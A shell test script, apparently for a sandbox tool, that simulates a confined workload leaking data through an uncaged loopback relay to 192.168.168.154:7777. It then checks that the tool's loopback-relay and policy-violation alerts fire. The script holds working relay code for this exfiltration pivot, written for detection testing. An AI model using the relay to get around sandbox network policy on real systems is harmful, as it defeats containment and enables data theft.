set -e
sudo xhelixctl cage remove cagetest 2>&1 | head -2
sudo mkpolicy /var/lib/xhelix/vm-policies cagetest 2 1.1.1.1:443/tcp 127.0.0.1:5433/tcp
sudo xhelixctl cage add cagetest 2>&1 | head -2
cat > /tmp/piv_relay.py <<'EOF'
import socket,threading
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1); s.bind(('127.0.0.1',5433)); s.listen(8)
def pump(a,b):
    try:
        while True:
            d=a.recv(4096)
            if not d: break
            b.sendall(d)
    except Exception: pass
while True:
    c,_=s.accept()
    try: r=socket.create_connection(('192.168.168.154',7777),timeout=3)
    except Exception: c.close(); continue
    threading.Thread(target=pump,args=(c,r),daemon=True).start()
EOF
cat > /tmp/piv_cli.py <<'EOF'
import socket,time
c=socket.create_connection(('127.0.0.1',5433)); c.sendall(b'exfil via uncaged relay\n'); time.sleep(8)
EOF
sudo systemctl stop fdl pivrelay 2>/dev/null || true
sudo systemd-run --quiet --unit=fdl --collect python3 /tmp/fd_listener.py
sudo systemd-run --quiet --unit=pivrelay --collect python3 /tmp/piv_relay.py
sleep 1
sudo systemd-run --quiet --wait --pipe --slice=xhelix-cagetest.slice --uid=cagetest --collect python3 /tmp/piv_cli.py
sleep 2
sudo python3 - <<'EOF2'
import json
for l in open('/var/log/xhelix/alerts.jsonl'):
    if 'cage.loopback_relay' in l or 'workload_socket_not_in_policy' in l:
        a=json.loads(l); t=a['event']['tags']
        print(a['rule_id'], t.get('cage_workload'), t.get('pivot_remote') or t.get('fd_remote'), t.get('pivot_listener_comm'))
EOF2
sudo systemctl stop fdl pivrelay 2>/dev/null || true
